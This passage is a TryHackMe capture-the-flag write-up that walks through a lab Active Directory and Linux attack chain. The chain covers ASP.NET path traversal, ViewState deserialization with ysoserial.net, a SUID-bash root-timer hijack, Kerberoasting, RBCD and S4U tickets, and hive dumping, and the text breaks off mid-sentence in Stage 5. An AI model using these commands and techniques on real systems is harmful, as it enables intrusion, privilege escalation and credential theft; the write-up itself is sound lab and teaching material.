
# TryHackMe — Side Quest 10 — CYPHER CREEK • OPEN ALL NIGHT — “The Scaling of Mt. Ransummit”

> Part of the Advent of Cyber 2026 Sidequest writeup series by Spark.Cakes. Flags, credentials and instance identifiers are redacted. Evidence files from the original package are not included in this repository; reference scripts are under `scripts/` with secrets redacted.

| | |
|---|---|
| **Room** | SQ10: The Scaling of Mt. Ransummit |
| **Points / Category / Difficulty** | 120 · Network · Insane |
| **Target network** | `192.168.140.0/24` reached through OpenVPN `tun0` (`<vpn-ip>/24`) |
| **Entry host** | `stream-web` — `192.168.140.10` (IIS 10 / ASP.NET 4.0.30319) |
| **Final target** | `summit-wallet` — `192.168.140.46:8080` (`POST /unlock`) |
| **Completed** | 2026-12-22 (UTC) |
| **Author** | Spark.Cakes |
| **Series** | Advent of Cyber 2026 — Sidequest 10 |
| **Named host flags** | 8 / 8 recovered; room closed by the operator |

> **Scope and instance notes.** The room's rules of engagement put the target network reachable over the VPN in scope and the VPN gateway itself out of scope; every action described here was against `192.168.140.0/24` through `tun0`. The room instance was reset at least once during the engagement (around 19:52 local, after creek-gw; the broker's uptime was 386 s afterwards). The re-armed instance kept the same addressing and flags; the stream-broker `broker.identity` queue appeared on the fresh instance. The room overview text says there are thirteen flags on the climb; the Task 2 answer panel in this instance exposed eight named host questions, and all eight were recovered. The room was closed by the operator at the end of the run, and no further target traffic was generated after that point.

## Table of contents

- [Flags at a glance](#flags-at-a-glance)
- [The story in one paragraph](#the-story-in-one-paragraph)
- [Chain at a glance](#chain-at-a-glance)
- [Tools used](#tools-used)
- [Stage 0 — Recon: the foot of the stream](#stage-0-recon-the-foot-of-the-stream)
- [Stage 1 — stream-web: “The Stream's Public Face”](#stage-1-stream-web-the-streams-public-face)
  - [1.1 The download page reads arbitrary files](#11-the-download-page-reads-arbitrary-files)
  - [1.2 web.config, the machineKey, and the legacy ViewState MAC](#12-webconfig-the-machinekey-and-the-legacy-viewstate-mac)
  - [1.3 TypeConfuseDelegate → command execution](#13-typeconfusedelegate-command-execution)
- [Stage 2 — stream-broker: “The Midnight Sweep”](#stage-2-stream-broker-the-midnight-sweep)
  - [2.1 An unauthenticated data bus behind the web tier](#21-an-unauthenticated-data-bus-behind-the-web-tier)
  - [2.2 The ninth queue: broker.identity](#22-the-ninth-queue-brokeridentity)
- [Stage 3 — creek-gw: “Where the stream leaves the town”](#stage-3-creek-gw-where-the-stream-leaves-the-town)
  - [3.1 The provisioning message is an SSH key](#31-the-provisioning-message-is-an-ssh-key)
  - [3.2 The writable maintenance script behind a root timer](#32-the-writable-maintenance-script-behind-a-root-timer)
  - [3.3 What the gateway already knew: SSSD's LDAP bind credentials](#33-what-the-gateway-already-knew-sssds-ldap-bind-credentials)
- [Stage 4 — creek-fs: “The Town's Records”](#stage-4-creek-fs-the-towns-records)
  - [4.1 LDAP, SPNs and a weak service password](#41-ldap-spns-and-a-weak-service-password)
  - [4.2 Creating the delegation identity](#42-creating-the-delegation-identity)
  - [4.3 SYSTEM on the file server and the next leap](#43-system-on-the-file-server-and-the-next-leap)
- [Stage 5 — DC-CREEK: “The Town's Keeper”](#stage-5-dc-creek-the-towns-keeper)
  - [5.1 Backup intent on the domain controller](#51-backup-intent-on-the-domain-controller)
  - [5.2 SeRestorePrivilege and the Google Updater task](#52-serestoreprivilege-and-the-google-updater-task)
  - [5.3 ntdsutil IFM and krbtgt](#53-ntdsutil-ifm-and-krbtgt)
- [Stage 6 — DC-CYPHER: “The Town's Crown”](#stage-6-dc-cypher-the-towns-crown)
  - [6.1 A child-domain golden ticket with parent ExtraSIDs](#61-a-child-domain-golden-ticket-with-parent-extrasids)
  - [6.2 The parent domain's IFM and the bridge account](#62-the-parent-domains-ifm-and-the-bridge-account)
- [Stage 7 — SUMMIT-DC: “Andy I. Tibet's Office”](#stage-7-summit-dc-andy-i-tibets-office)
  - [7.1 From cypher.local to SUMMIT-DC](#71-from-cypherlocal-to-summit-dc)
  - [7.2 Publishing a rogue CA](#72-publishing-a-rogue-ca)
  - [7.3 A forged Administrator certificate](#73-a-forged-administrator-certificate)
  - [7.4 PKINIT rejected, LDAPS Schannel accepted](#74-pkinit-rejected-ldaps-schannel-accepted)
  - [7.5 Flag 7 and the managing partner's memo](#75-flag-7-and-the-managing-partners-memo)
- [Stage 8 — The Summit vaults: five shares and “The Vault Door”](#stage-8-the-summit-vaults-five-shares-and-the-vault-door)
  - [8.1 Keystone KMS: an unauthenticated secret store with a mirror](#81-keystone-kms-an-unauthenticated-secret-store-with-a-mirror)
  - [8.2 Share 1: the mirror SSRF (summit-vault, .41)](#82-share-1-the-mirror-ssrf-summit-vault-41)
  - [8.3 Share 2: summit-sign (.42), a pager escape, and signd memory](#83-share-2-summit-sign-42-a-pager-escape-and-signd-memory)
  - [8.4 Share 3: summit-sql (.43), EfsPotato, and the Key Escrow backup](#84-share-3-summit-sql-43-efspotato-and-the-key-escrow-backup)
  - [8.5 Lagrange over GF(256), and Flag 8](#85-lagrange-over-gf256-and-flag-8)
- [Dead ends and counterevidence](#dead-ends-and-counterevidence)
- [Root causes and defensive lessons](#root-causes-and-defensive-lessons)
- [Result and validation status](#result-and-validation-status)
  - [Submission and provenance notes](#submission-and-provenance-notes)
- [Timeline](#timeline)
- [Appendix A — reusable request snippets](#appendix-a-reusable-request-snippets)
  - [A.1 stream-web](#a1-stream-web)
  - [A.2 stream-broker](#a2-stream-broker)
  - [A.3 creek-gw maintenance timer](#a3-creek-gw-maintenance-timer)
  - [A.4 RBCD and S4U](#a4-rbcd-and-s4u)
  - [A.5 DC-CREEK backup intent](#a5-dc-creek-backup-intent)
  - [A.6 Parent-domain golden ticket](#a6-parent-domain-golden-ticket)
  - [A.7 SUMMIT-DC PKI targets](#a7-summit-dc-pki-targets)
  - [A.8 KMS mirror and vault unlock](#a8-kms-mirror-and-vault-unlock)
- [Appendix B — package contents and provenance](#appendix-b-package-contents-and-provenance)
- [References and artifacts](#references-and-artifacts)

---
## Flags at a glance

| # | Flag | Where it lived |
|---|---|---|
| 1 | `THM{████…}` | `C:\inetpub\CypherCreekStream\App_Data\flag.txt`, read through the `Download.aspx` path traversal |
| 2 | `THM{████…}` | Retained `broker.identity` node-identity message on stream-broker's unauthenticated `/api/peek` |
| 3 | `THM{████…}` | `/root/flag.txt` on creek-gw, copied out by the root-run databus maintenance script |
| 4 | `THM{████…}` | `C:\Users\Administrator\Desktop\flag.txt` on creek-fs, via RBCD S4U2Proxy as Administrator |
| 5 | `THM{████…}` | `C:\Users\Administrator\Desktop\flag.txt` on DC-CREEK, via SMB backup-intent open as `CREEK-FS$` |
| 6 | `THM{████…}` | DC-CYPHER Administrator desktop, read with a child-domain golden ticket carrying parent-domain ExtraSIDs |
| 7 | `THM{████…}` | `C:\Users\Administrator\Desktop\flag.txt` on SUMMIT-DC, after rogue-CA certificate authentication over LDAPS |
| 8 | `THM{████…}` | `POST /unlock` on the summit-wallet vault after reconstructing the key from shards 1–3 |

**Evidence caveat.** Flags 1, 2, 4, 5 and 7 have raw captures or as-read files in `evidence/`; Flags 3, 6 and 8 are preserved as transcript-derived excerpts of the terminal output, not as raw files. The stream-broker instance re-arm and the automated SUMMIT-DC submit are called out in **Result and validation status**. `evidence/evidence_index.md` lists the provenance of every evidence file.

## The story in one paragraph

`stream-web` is an old ASP.NET WebForms site with a file-download page that concatenates the `file` parameter onto the application directory. `../App_Data/flag.txt` gives the first flag, and `../web.config` leaks a pinned `machineKey` plus a DataBus endpoint and token. Because the config selects `compatibilityMode="Framework20SP1"`, the ViewState MAC is the legacy `HMAC-SHA1(validationKey, body || LE32(__VIEWSTATEGENERATOR))`; a TypeConfuseDelegate ViewState payload built with ysoserial.net fires as the IIS AppPool, and a small PowerShell command agent gives a stable channel into the network. That channel reaches `stream-broker` at `192.168.140.11:8808`, a `CypherDataBus/1.2` broker with no authentication on `/api/peek`; the retained `gw.provision` message contains the `svc-databus` SSH key for `creek-gw`, and after the room instance is re-armed a ninth retained queue, `broker.identity`, returns the second flag. SSH as `svc-databus` on creek-gw finds `/opt/databus/bin/spool-maint.sh` writable by that account and executed as root by `databus-maint.timer` every two minutes; a two-line `pwn.sh` makes `/usr/bin/bash` SUID-root and copies `/root/flag.txt` for the third flag, while `/etc/sssd/sssd.conf` leaks the `svc-sssd` LDAP bind password. LDAP as `svc-sssd` in `creek.cypher.local` reveals that `CREEK-FS$` is the only member of `Backup Operators` and that the Kerberoastable `svc-bkpexec` account (`HTTP/creek-fs.creek.cypher.local`) has `GenericWrite` over the `CREEK-FS$` computer object. Cracking `svc-bkpexec` gives `[redacted]`; writing `msDS-AllowedToActOnBehalfOfOtherIdentity` to `CREEK-FS$` and creating `RBCDBOT$` over SAMR gives an S4U2Self/S4U2Proxy ticket for `cifs/CREEK-FS` as Administrator and the fourth flag. Scheduling a task on creek-fs through `atsvc` gives SYSTEM, and the local SAM yields the `CREEK-FS$` machine hash. That account's `Backup Operators` membership lets it open `C$` on DC-CREEK with `FILE_OPEN_FOR_BACKUP_INTENT` (fifth flag) and overwrite `C:\Program Files (x86)\Google\GoogleUpdater\143.0.7482.0\updater.exe` using `SeRestorePrivilege`; the `GoogleUpdaterTaskSystem` scheduled task runs the replacement as `S-1-5-18`, and an `ntdsutil` IFM snapshot pulled back with the same backup-intent primitive gives `krbtgt` for `creek.cypher.local`. A golden ticket for the child domain with ExtraSIDs for the parent `cypher.local` Enterprise Admins and Domain Admins crosses the forest trust, and a cross-realm `cifs/DC-CYPHER.cypher.local` ticket reads the sixth flag from the parent DC. Repeating the IFM extraction on DC-CYPHER gives the parent `krbtgt`, the parent `Administrator` hash and a cross-forest service account, `svc-pkibridge`; resetting its password and binding LDAP to SUMMIT-DC as that account exposes a `WriteProperty` ACE on `NTAuthCertificates`, the CA container and AIA. Publishing a rogue CA (`SummitBridgeRoot2`) and a forged `Administrator` certificate (SID `-500`, UPN `Administrator@ransummit.summit`) does not [redacted] PKINIT (`KDC_ERROR_CLIENT_NOT_TRUSTED`) but is accepted by LDAPS Schannel, giving a certipy LDAP shell as `RANSOMMIT\Administrator`; `sq10da` is created in Domain Admins and reads the seventh flag plus the managing partner's memo. The memo describes five Shamir shares with a three-share quorum over the field of 256 elements and a hidden YETI. The three needed shares come from the custody nodes: the Keystone KMS on `.41:8080` has a `/kms/v1/custody/mirror?target=` SSRF that fetches the internal `SHARD-VAULT-01` from `127.0.0.1:9900`; `signer.lane` on summit-sign can run `journalctl` as root with `SYSTEMD_PAGER`, and the pager script reads the `signd` process memory to recover `SUMMIT_SHARD2`; and `sq10da` on summit-sql uses `xp_cmdshell` plus an EfsPotato-style impersonation to reach SYSTEM, copies the EFS-protected `Blizzard Bear` profile, restores `keyescrow.bak` as `KeyEscrow`, reads `CustodyKEK`, and decrypts `ShardDB.dbo.KeyShards` row 3. Lagrange interpolation over GF(256) with the AES polynomial `0x11b` reconstructs `[redacted]`, and `POST /unlock` on the vault returns the eighth flag.

## Chain at a glance

```text
192.168.140.10  stream-web  (IIS 10 / ASP.NET 4.0.30319)
  │  GET /Download.aspx?file=../App_Data/flag.txt       → FLAG 1
  │  GET /Download.aspx?file=../web.config              → machineKey, DataBus endpoint + token
  │  machineKey (Framework20SP1) → forged ViewState TypeConfuseDelegate → RCE as IIS APPPOOL\cyphercreekstream
  ▼
192.168.140.11:8808  stream-broker  (CypherDataBus/1.2, no auth on /api/peek)
  │  gw.provision → svc-databus SSH key for creek-gw
  │  after room re-arm: broker.identity (retained node-identity) → FLAG 2
  ▼
192.168.140.20  creek-gw  (SSH as svc-databus)
  │  /opt/databus/bin/spool-maint.sh writable by svc-databus, run as root by databus-maint.timer (2 min)
  │  appended pwn.sh → chmod 4755 /usr/bin/bash + copy /root/flag.txt → FLAG 3
  │  /etc/sssd/sssd.conf → svc-sssd@creek.cypher.local / [redacted]
  ▼
creek.cypher.local  (LDAP tunnel 1447; SMB tunnels 1445 / 1446)
  │  svc-sssd LDAP enumeration; Kerberoast svc-bkpexec (HTTP/creek-fs) → [redacted]
  │  GenericWrite on CREEK-FS$ → RBCD: RBCDBOT$ created via SAMR
  │  S4U2Self / S4U2Proxy → cifs/CREEK-FS as Administrator → \\CREEK-FS\...\flag.txt → FLAG 4
  │  atsvc → SYSTEM on creek-fs → SAM → CREEK-FS$ NTLM [redacted]
  ▼
DC-CREEK 192.168.140.30  (creek.cypher.local child DC)
  │  CREEK-FS$ is sole member of BUILTIN\Backup Operators
  │  FILE_OPEN_FOR_BACKUP_INTENT on C$ as CREEK-FS$ → \\DC-CREEK\...\flag.txt → FLAG 5
  │  FILE_OVERWRITE_IF (SeRestorePrivilege) overwrites GoogleUpdater 143.0.7482.0\updater.exe
  │  GoogleUpdaterTaskSystem runs it as S-1-5-18 → whoami = nt authority\system → ntdsutil IFM
  │  secretsdump(ifm ntds.dit + SYSTEM + SECURITY) → creek.cypher.local krbtgt [redacted]...
  ▼
DC-CYPHER 192.168.140.31  (cypher.local parent DC)
  │  impacket-ticketer: TGT for creek.cypher.local + ExtraSIDs cypher.local EA -519 / DA -512
  │  krb_chain.py → cross-realm cifs/DC-CYPHER.cypher.local (KDC tunnels 1450 / 1451, SMB 1452)
  │  → \\DC-CYPHER\C$\Users\Administrator\Desktop\flag.txt → FLAG 6
  │  DC-CYPHER IFM → cypher.local\krbtgt, Administrator NTLM, svc-pkibridge (RID 1257)
  ▼
SUMMIT-DC 192.168.140.40  (ransummit.summit forest)
  │  reset svc-pkibridge password via net.exe ... /domain from DC-CYPHER
  │  svc-pkibridge LDAP bind → WriteProperty ACE on NTAuthCertificates / CA / AIA
  │  publish rogue CA SummitBridgeRoot2 (thumb [redacted]...) to all three objects
  │  forge CN=Administrator / SID -500 / UPN Administrator@ransummit.summit client cert
  │  PKINIT → KDC_ERROR_CLIENT_NOT_TRUSTED; LDAPS Schannel → certipy LDAP shell as RANSOMMIT\Administrator
  │  create sq10da in Domain Admins → read flag.txt + partners' memo → FLAG 7
  ▼
Summit custody nodes
  │  summit-vault .41:8080  KMS SSRF /kms/v1/custody/mirror → 127.0.0.1:9900/SHARD-VAULT-01 → S1 (x=1)
  │  summit-sign  .42       signer.lane → sudo SYSTEMD_PAGER journalctl → root → ptrace signd → S2 (x=2)
  │  summit-sql   .43       sq10da → xp_cmdshell (svc_sqlsummit) → EfsPotato SYSTEM → Blizzard Bear backup
  │                         → restore KeyEscrow → CustodyKEK → decrypt ShardDB row 3 → S3 (x=3)
  ▼
Shamir 3-of-5 over GF(256), polynomial 0x11b (Lagrange at x = 0)
  │  key = [redacted]
  ▼
http://192.168.140.46:8080/unlock (summit-wallet, via Squid 192.168.140.250:8080)
  └─ {"ok": true, "flag": "THM{████…}"} → FLAG 8
```

## Tools used

- `curl` / `curl.exe` and Python 3 for HTTP probing, JSON handling and the custom scripts.
- Impacket: SMB client, `impacket-ticketer`, `impacket-secretsdump`, SAMR/atsvc/services RPC tooling.
- `ysoserial.net` (ViewState / TypeConfuseDelegate) under Mono in a rootless container; Python HMAC validation of the legacy ViewState MAC.
- `hashcat` for the Kerberoast TGS; `kinit` / `kvno` for the S4U2Self and S4U2Proxy exchange.
- OpenSSH on both Linux and Windows clients, including Windows `ssh.exe` with an `SSH_ASKPASS` helper for summit-sign.
- `certipy` v5.1.0 (`auth -pfx ... -ldap-shell`), plus Python `cryptography` / `pyasn1` to build the rogue CAs and the forged Administrator certificate.
- PowerShell / .NET `DirectoryEntry` for LDAP `cACertificate` writes, and `ntdsutil` / `reg save` on the DCs.
- A sanitized EfsPotato C# variant compiled with the target's `csc.exe`; Go cross-compiled Windows payloads.
- Squid proxy `192.168.140.250:8080` for `.41:8080` and `.46:8080`; OpenSSL for certificate inspection.

---

## Stage 0 — Recon: the foot of the stream

The VPN assigned `tun0` address `<vpn-ip>/24` and a route to `192.168.140.0/24` through the room gateway. From the attack box, only one challenge host answered directly: `192.168.140.10:80`, **stream-web**, an IIS 10 / ASP.NET 4.0.30319 site titled "Cypher Creek Stream". The data-bus port on `.11`, and the directory, SMB, Kerberos and LDAP ports on the other hosts, did not answer from the attack box. A Squid proxy at `192.168.140.250:8080` later provided the only working route from the attack box to the web services on the summit segment (`.41:8080` and `.46:8080`).

The Task 2 panel maps the eight named flags to hosts:

| Task question | Host | Address |
|---|---|---|
| The Stream's Public Face | stream-web | `192.168.140.10` |
| The Midnight Sweep | stream-broker | `192.168.140.11` |
| Where the stream leaves the town | creek-gw | `192.168.140.20` |
| The Town's Records | creek-fs | `192.168.140.25` |
| The Town's Keeper | DC-CREEK | `192.168.140.30` |
| The Town's Crown | DC-CYPHER | `192.168.140.31` |
| Andy I. Tibet's Office | SUMMIT-DC | `192.168.140.40` |
| The Vault Door | summit-wallet | `192.168.140.46` |

Supporting hosts on the climb: `summit-vault` (`.41`), `summit-sign` (`.42`), `summit-sql` (`.43`), `summit-registry` (`.44`), `summit-ops` (`.45`), and Squid (`.250:8080`).

The first pages were `Default.aspx` (a `txtSearch` box with a `btnSearch` button), `Streams.aspx` and `Download.aspx?file=<name>`. The site's error page exposed `ASP.NET 4.0.30319`, `IIS 10`, and the application directory `C:\inetpub\CypherCreekStream`. The path forward was to reach the host's file system.

## Stage 1 — stream-web: “The Stream's Public Face”

**Answer:** `THM{████…}`

### 1.1 The download page reads arbitrary files

`Download.aspx` took the `file` argument and joined it to the application directory without canonicalisation. `GET /Download.aspx?file=../web.config` returned the live configuration (1,930 bytes), and the same traversal reached `App_Data\flag.txt`:

```http
GET /Download.aspx?[redacted] HTTP/1.1
Host: 192.168.140.10
```

```http
HTTP/1.1 200 OK
Cache-Control: private
Content-Disposition: attachment; filename="flag.txt"
Content-Length: 39
Content-Type: application/octet-stream
Date: Mon, 21 Dec 2026 18:02:16 GMT
Server: Microsoft-IIS/10.0
X-Aspnet-Version: 4.0.30319
X-Powered-By: ASP.NET

THM{████…}
```

The response file is `C:\inetpub\CypherCreekStream\App_Data\flag.txt`. The raw response is retained in `evidence/flag1_streamweb_http.txt`; the same body was first captured at `16:25:39 GMT` and the archived raw file is a later re-fetch at `18:02:16 GMT`.

### 1.2 `web.config`, the machineKey, and the legacy ViewState MAC

The leaked configuration contained the DataBus endpoint and token and a pinned `machineKey`:

```xml
<appSettings>
  <add key="DataBus.Endpoint" value="http://192.168.140.11:8808" />
  <add key="DataBus.PublishQueue" value="web.telemetry" />
  <add key="DataBus.EventQueue" value="web.events" />
  <add key="DataBus.ServiceToken" value="[redacted]" />
</appSettings>
<system.web>
  <pages enableViewStateMac="true" viewStateEncryptionMode="Never" />
  <compilation debug="false" targetFramework="4.5" />
  <httpRuntime targetFramework="4.5" enableVersionHeader="true" />
  <machineKey
    compatibilityMode="Framework20SP1"
    validationKey="[redacted]"
    decryptionKey="[redacted]"
    validation="SHA1"
    decryption="AES" />
  <customErrors mode="Off" />
</system.web>
```

Two properties of this configuration matter. First, `compatibilityMode="Framework20SP1"` selects the legacy ViewState MAC rather than the .NET 4.5 purpose-derived key path. Second, `validation="SHA1"`, `viewStateEncryptionMode="Never"`, and a live `__VIEWSTATEGENERATOR` of `CA0B0334` on `/Default.aspx` reduce the MAC check to:

```text
MAC = HMAC-SHA1(validationKey, payload_body || LE32(0xCA0B0334))
```

That formula was checked against a normal `/Default.aspx` ViewState sample before a payload was built. The raw config is in `evidence/flag1_webconfig.txt`; the transcript-derived ViewState notes are in `evidence/flag1_viewstate_rce.txt`.

### 1.3 TypeConfuseDelegate → command execution

A `TypeConfuseDelegate` ViewState payload was generated with `ysoserial.net` (run under Mono in a rootless container):

```text
mono ysoserial.exe -p [redacted] -g TypeConfuseDelegate -c "<command>" \
  --generator=CA0B0334 --validationalg=SHA1 \
  --validationkey=$VK --decryptionkey=$DK --islegacy
```

The base64 payload was posted as `__VIEWSTATE` to `/Default.aspx` together with `__VIEWSTATEGENERATOR=CA0B0334`, a fresh `__EVENTVALIDATION` from a normal GET, `txtSearch=news` and `btnSearch=Search`. The response was the expected gadget stack trace:

```text
HTTP/1.1 500 Internal Server Error
[InvalidCastException: Unable to cast object of type
 'System.Collections.Generic.SortedSet`1[System.String]' to type 'System.Web.UI.Pair'.]
   System.Web.UI.HiddenFieldPageStatePersister.Load() +208
```

The command ran before the cast failure. A first payload ran `cmd /c echo pwned_RCE > C:\Windows\Temp\pwn.txt`; reading the file back through the same `Download.aspx` traversal returned `pwned_RCE`. A later command started a PowerShell command agent that connected back from `IIS APPPOOL\cyphercreekstream` on stream-web to `<vpn-ip>:4445`. That agent became the stable command channel and the springboard for tunnelling into `192.168.140.0/24`. The command text is saved in `tcd_cmd.txt`.

The same config also handed over the broker address and DataBus service token, which led directly to Stage 2.

## Stage 2 — stream-broker: “The Midnight Sweep”

**Answer:** `THM{████…}`

### 2.1 An unauthenticated data bus behind the web tier

From the stream-web command agent, `curl.exe` reached the broker on `192.168.140.11:8808`:

```text
curl.exe -s http://192.168.140.11:8808/api/queues
```

The service identified itself as `CypherDataBus/1.2` on Python 3.12.3. It exposed `/api/queues`, `/api/peek?queue=<name>`, `/api/sub` and `/api/pub`, and none of them required authentication. The initial queue list held eight entries:

| Queue | What it held |
|---|---|
| `web.telemetry` | Viewer telemetry from stream-web |
| `web.events` | Web-tier event stream |
| `gw.provision` | Retained deployment handoff — the `svc-databus` SSH private key for creek-gw |
| `gw.deploy` | `svc-deploy` key material for creek-gw (not needed) |
| `gw.provision.bak` | A retained backup of the provisioning handoff |
| `db.replication` | PostgreSQL DSN/credentials for `creek-sql.creek.cypher.local` |
| `backup.jobs` | S3 credentials for `creek-backup.creek.cypher.local` (bucket `databus-spool`) |
| `admin.notify` | Operations console URL (`http://creek-ops.creek.cypher.local/console`), requiring creek SSO |

`GET /api/peek?queue=gw.provision` returned the private key, which was saved as `databus_key` (464 bytes) and used in Stage 3. The backups and credentials in the other queues were read for context, but only `admin.notify` pointed outside the local hosts and it required creek SSO; it was not needed. At this point there was no flag on the broker: `/api/flag`, `/flag`, `/api/admin` and `/api/sweep` returned 404, and guessed queue names (flag, midnight, sweep, case variants, a NUL byte, traversal-shaped names) also returned 404.

### 2.2 The ninth queue: `broker.identity`

The room page went down around 19:52 local and came back with a fresh instance. On the new broker the uptime was 386 s, and `/api/queues` now listed nine queues. The new one was `broker.identity`, depth 1. Peeking at it from stream-web returned (raw response in `evidence/flag2_broker_identity.txt`):

```json
{
  "queue": "broker.identity",
  "messages": [
    {
      "retained": true,
      "ts": "2026-10-18T22:14:00Z",
      "payload": {
        "type": "node-identity",
        "note": "stream-broker self-attestation marker. Published at service start from /root/flag.txt so relay fleets can verify the originating node in spool batch headers.",
        "node": "stream-broker",
        "marker": "THM{████…}"
      }
    }
  ]
}
```

The message is a retained self-attestation published at broker startup; on the first instance the queue did not exist. The local room automation recorded the first stream-broker submit as `success=False` during the reset window, but after the instance came back the room progress moved from `2/21` to `4/21` when creek-fs was accepted, showing that stream-broker was accepted in that interval even though no successful submit line exists in the local log. This nuance is repeated in **Result and validation status**.

## Stage 3 — creek-gw: “Where the stream leaves the town”

**Answer:** `THM{████…}`

### 3.1 The provisioning message is an SSH key

Back on stream-broker, `GET /api/peek?queue=gw.provision` returned a retained
provisioning handoff. It named the relay target and attached the OpenSSH private key:

```text
creek-gw 192.168.140.20:22
user: svc-databus
spool: /opt/databus/spool
key comment: svc-databus@stream-broker (data-bus push key -> creek-gw)
```

The key was an ed25519 OpenSSH private key (464 bytes on disk). It was copied onto
stream-web at `C:\Windows\Temp\databus_key`; the AppPool could read it, so the SSH
client could use it. From stream-web:

```text
C:\Windows\System32\OpenSSH\ssh.exe -i C:\Windows\Temp\databus_key ^
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=NUL -o BatchMode=yes ^
  [redacted]
```

The login worked as `uid=1001(svc-databus)` on `creek-gw`.

### 3.2 The writable maintenance script behind a root timer

Initial shell output on `creek-gw`:

- `/opt/databus/spool` was empty; `/opt/databus/bin` was owned by
  `svc-databus:svc-databus`.
- `/opt/databus/bin/spool-maint.sh` was writable by `svc-databus`.
- A systemd timer, `databus-maint.timer`, activated `databus-maint.service` as root
  every two minutes (`OnUnitActiveSec=2min`; `ExecStart=/opt/databus/bin/spool-maint.sh`).
  This is the classic pattern of a root cron/systemd job executing a path the service
  account can overwrite.

The script was extended with a call to a second file:

```text
/opt/databus/bin/pwn.sh
```

`pwn.sh` did two jobs when the timer next fired as root:

1. `chmod 4755 /usr/bin/bash` — leaving a SUID-root shell on disk;
2. copied `/root/flag.txt` into the service account's home as a readable file
   (`/home/svc-databus/_root__root_flag.txt`), plus other `*flag*` files.

The next timer tick ran the script as root:

```text
-rwsr-xr-x 1 root root 1446024 Mar 31  2024 /usr/bin/bash
ls -l /root -> drwx------ 5 root root ... (still unreadable to svc-databus)
/usr/bin/bash -p [redacted] 'id'
uid=1001(svc-databus) gid=1001(svc-databus) euid=0(root) groups=1001(svc-databus)
```

`/root/flag.txt` (34 bytes, `-r-------- root root`) was copied out through the SUID
shell:

```text
cat /home/svc-databus/_root__root_flag.txt
THM{████…}
```

(Transcript-derived excerpt in `evidence/flag3_creekgw_root.txt`.)

### 3.3 What the gateway already knew: SSSD's LDAP bind credentials

With root on `creek-gw`, the next useful file was `/etc/sssd/sssd.conf`:

```ini
[domain/creek.cypher.local]
...
ldap_default_bind_dn = CN=svc-sssd,OU=Service Accounts,OU=Cypher Creek,DC=creek,DC=cypher,DC=local
ldap_default_authtok_type = password
ldap_default_authtok = [redacted]
```

That gave a domain account for LDAP binds into `creek.cypher.local`:
`svc-sssd@creek.cypher.local` / `[redacted]`. The `svc-sssd` password was then
reused over plain LDAP through the stream-web tunnel at `127.0.0.1:1447`.

`/home/svc-deploy/NOTES.md` mentioned that deploy credentials had been rotated into an
"ops vault" on 2026-09-30, and the `gw.deploy` queue held the matching deploy key; none
of that was needed for the path forward.

**Flag 3:**

```text
THM{████…}
```

## Stage 4 — creek-fs: “The Town's Records”

**Answer:** `THM{████…}`

### 4.1 LDAP, SPNs and a weak service password

Over the creek-gw LDAP tunnel (`ldap://127.0.0.1:1447`) as
`svc-sssd@creek.cypher.local`:

- The domain contained about 190 users. Group membership showed the usual
  privileged groups and one interesting fact: **`Backup Operators` had exactly one
  member, `CREEK-FS$`**.
- 13 accounts held SPNs. One of them, `svc-bkpexec`, had
  `HTTP/creek-fs.creek.cypher.local`.
- Kerberoasting the SPN accounts returned nine RC4 `etype 23` TGS tickets. Hashcat
  against a wordlist with rules cracked `svc-bkpexec` to:

```text
svc-bkpexec : [redacted]
```

- A DACL review of the computer object `CREEK-FS$` showed that `svc-bkpexec` had
  **GenericWrite** on the object. That is the resource-based constrained delegation
  (RBCD) primitive: write `msDS-AllowedToActOnBehalfOfOtherIdentity`, and any account
  we control can then impersonate a privileged user to the target service.

### 4.2 Creating the delegation identity

The first attempt to create a machine account and set its password through plain LDAP
failed: the `unicodePwd` write requires a secure channel (LDAPS or an encrypted LDAP
session). The path that worked was:

1. Use `svc-bkpexec` / `[redacted]` over SMB/SAMR to create a computer account we
   controlled, `RBCDBOT$` (password `[redacted]`).
2. Write `msDS-AllowedToActOnBehalfOfOtherIdentity` on `CREEK-FS$` with a security
   descriptor granting RBCDBOT$ the "allowed to act" right. The working staging was
   `rbcd_samr.py` over SMB (tunnel 1446) for the machine account and LDAP (tunnel 1447)
   for the delegation attribute; `do_rbcd2.sh` then ran the `kvno` chain. Readback showed
   the attribute present and the SD flags `0xf01ff`.
3. On creek-gw, where the Kerberos client and the domain KDC were reachable, `kinit`
   as `RBCDBOT$`, then run the S4U2Self/S4U2Proxy chain with `kvno`:

```text
kinit 'RBCDBOT$@CREEK.CYPHER.LOCAL'
kvno -U Administrator 'RBCDBOT$@CREEK.CYPHER.LOCAL'     # S4U2Self
kvno -I Administrator cifs/CREEK-FS.creek.cypher.local   # S4U2Proxy
```

The resulting ccache held a `cifs/CREEK-FS.creek.cypher.local` service ticket with
the identity **Administrator** (kvno 5, kvno 2, no recovery/AS-REP oddities). The
ticket was used over the existing `127.0.0.1:1445` creek-fs SMB tunnel to read the
Administrator desktop:

```text
C:\Users\Administrator\Desktop\flag.txt
THM{████…}

C:\Users\Administrator\Desktop\NOTICE.txt
Cypher Creek -- town file services.
Administered by Summit Capital Partners (interim).
```

Raw copies: `evidence/flag4_creekfs_flag.txt`, `evidence/flag4_creekfs_notice.txt`.

### 4.3 SYSTEM on the file server and the next leap

With an Administrator service ticket for CREEK-FS, the Task Scheduler RPC (`atsvc`)
over the same SMB tunnel was used to schedule a task and run it as `SYSTEM`:

```text
whoami -> nt authority\system
hostname -> creek-fs
```

From that context, the SAM/SECURITY/SYSTEM hives were dumped (`reg save`) and copied
back. `secretsdump` on the local hives produced:

- local Administrator NTLM: [redacted]]`
- machine account **CREEK-FS$ NTLM: [redacted]]`**
- `DPAPI_SYSTEM` keys; no cached domain logons, no plaintext service credentials in
  LSA.

That machine-account hash is the pivot for Stage 5: AD group enumeration had already
shown `CREEK-FS$` is the sole member of `BUILTIN\Backup Operators` in
`creek.cypher.local`. SYSVOL on both DCs was readable from creek-fs, but a search for
`cpassword`/GPP secrets found nothing (one empty GPO
`{[redacted-guid]}`, default policies).

**Flag 4:**

```text
THM{████…}
```

## Stage 5 — DC-CREEK: “The Town's Keeper”

**Answer:** `THM{████…}`

### 5.1 Backup intent on the domain controller

`CREEK-FS$` was the only member of `BUILTIN\Backup Operators` in
`creek.cypher.local`, which puts the machine account in a group that holds
`SeBackupPrivilege` and `SeRestorePrivilege` on domain controllers. On SMB, the
server activates the backup/restore privilege checks for a request when the client
opens the file with `FILE_OPEN_FOR_BACKUP_INTENT` (`0x4000`).

`bk_get.py` opened `\\DC-CREEK.creek.cypher.local\C$` through the local tunnel on
port 1446, authenticated as `CREEK-FS$` with its NTLM hash
